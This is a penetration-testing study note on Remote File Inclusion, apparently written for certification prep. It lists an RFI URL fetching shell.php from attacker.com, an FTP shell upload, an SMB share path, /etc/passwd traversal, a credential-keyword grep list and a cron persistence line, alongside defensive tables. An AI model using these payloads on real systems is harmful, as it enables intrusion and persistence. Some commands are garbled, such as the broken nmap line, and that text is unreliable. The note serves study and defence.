```markdown
---
tags:
  - cpts
  - penetration-testing
  - rfi
date: "2023-11-09"
status: complete
difficulty: intermediate
---

# Remote File Inclusion (RFI)

> **🎯 Objective:** Understand and exploit Remote File Inclusion vulnerabilities.

---

## 📋 Overview

Remote File Inclusion (RFI) is a web application vulnerability that allows an attacker to include remote files on the server. This can be exploited via HTTP, FTP, or SMB protocols.

**Key Concepts:**
- RFI
- LFI
- Web Application Vulnerabilities

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-vhosts,http-userdir-enum,http-apache-negotiation,http-default-accounts,http Enumerating web application details.
```

### Service-Specific Enumeration
```bash
curl http://target.com/?file=../../../../etc/passwd
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `shell.php` | Remote shell access |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Remote File Inclusion (RFI) via HTTP | Full server compromise | Critical |
| RFI via FTP | Unauthorized file access | High |
| RFI via SMB | Network-wide impact | Critical |

### Misconfiguration Checklist
- [ ] Unrestricted `include` or `require` directives in PHP code.
- [ ] Missing input validation for user-supplied parameters.
- [ ] Insecure server configurations allowing remote file inclusion.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: HTTP RFI
```bash
http://target.com/?file=http://attacker.com/shell.php
```

### Attack Vector 2: FTP RFI
```bash
curl -T /path/to/local_shell.php ftp://target.com/shell.php
```

### Attack Vector 3: SMB RFI
```bash
\\attacker.com\share\shell.php
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
whoami
sudo -l
```

### Persistence & Lateral Movement
```bash
echo "*/5 * * * * /usr/bin/php /var/www/html/shell.php" > /etc/cron.d/persistent_shell
```

---

## 🗺️ Exam Mental Model

```text
RFI -> HTTP/FTP/SMB -> Remote File Inclusion -> Server Compromise
```

> [!SUCCESS] RFI Rule of Thumb
> Always validate user input to prevent remote file inclusion.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| RFI via HTTP | WAF rules, IDS/IPS signatures | Input validation, secure coding practices |
| RFI via FTP | Network monitoring, firewall rules | Disable FTP if not needed |
| RFI via SMB | File integrity checks, network segmentation | Least privilege access |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Validate all user inputs to prevent RFI.
> 2. Use secure coding practices and WAF rules for detection.
> 3. Disable unnecessary services like FTP and SMB.

---

## 🔗 Related Topics

- [[LFI]]
- [[Web Application Security]]
- [[Input Validation]]

---

## 🧪 Practice

- [ ] HTB Room: RFI
- [ ] CTF Challenge: Web Exploitation
- [ ] Reproduce exploit manually without tools
```